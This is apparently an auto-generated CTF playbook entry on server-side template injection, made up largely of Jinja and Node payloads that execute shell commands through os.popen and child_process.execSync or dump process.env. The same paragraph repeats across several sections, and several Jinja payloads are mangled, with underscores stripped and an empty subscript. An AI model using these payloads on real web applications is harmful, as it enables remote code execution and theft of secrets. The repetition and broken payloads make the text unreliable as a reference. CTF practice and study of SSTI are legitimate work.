# ssti

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0C9448340D2B8066`
> Repository: ByamB4/Common-CTF-Challenges
> Original path: web/ssti/README.md
> Source: https://github.com/ByamB4/Common-CTF-Challenges/blob/fa3d3f5fd43e723c163ef2fe568c6c724091745f/web/ssti/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Common CTF Challenges
**Difficulty:** 

## Description

Using os.wrap_close {{'_'.class.base.subclasses()}} {{request.application.globals.builtins.import('os').popen('id').read()}} {{'_'.class.base.subclasses()[].init.globals['sys'].modules['os'].popen('id').read()}} Using other parameters

## Concept

Using os.wrap_close {{'_'.class.base.subclasses()}} {{request.application.globals.builtins.import('os').popen('id').read()}} {{'_'.class.base.subclasses()[].init.globals['sys'].modules['os'].popen('id').read()}} Using other parameters

## Objective

Reproduce the documented solution for ssti and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Jinja
- Node

## Tools

file

## Phases

### analysis: Jinja

Using os.wrap_close {{'_'.class.base.subclasses()}} {{request.application.globals.builtins.import('os').popen('id').read()}} {{'_'.class.base.subclasses()[].init.globals['sys'].modules['os'].popen('id').read()}} Using other parameters

**Expected:** {% if session.update({request.args.key:self._TemplateReference__context.cycler.__init__.__globals__.os.popen(request.args.command).read()}) == 1 %}{% endif %}&command=id&key=payload

### analysis: Node

Method 1

**Expected:** {{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}
#{7*7}
#{JSON.stringify(this.constructor.constructor('return process.env')())}
#{this.constructor.constructor('return process.mainModule.require("child_process").execSync("id", { encoding: "utf8" })')()}
{{this.constructor.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}

## Source

- Repository: `ByamB4/Common-CTF-Challenges`
- Path: `web/ssti/README.md`
- Commit: `fa3d3f5fd43e723c163ef2fe568c6c724091745f`
- URL: https://github.com/ByamB4/Common-CTF-Challenges/blob/fa3d3f5fd43e723c163ef2fe568c6c724091745f/web/ssti/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
